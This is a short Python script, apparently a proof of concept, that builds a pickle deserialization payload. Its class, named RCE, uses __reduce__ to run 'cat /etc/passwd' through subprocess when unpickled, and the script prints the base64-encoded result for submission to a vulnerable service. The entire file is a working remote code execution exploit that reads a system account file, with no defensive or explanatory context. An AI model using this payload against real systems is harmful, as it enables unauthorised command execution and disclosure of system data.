#!/usr/bin/env python3

import pickle
import base64

class RCE:
    def __reduce__(self):
        import subprocess
        return (subprocess.check_output, (['cat', '/etc/passwd'],))

payload = base64.urlsafe_b64encode(pickle.dumps(RCE())).decode()
print(payload)
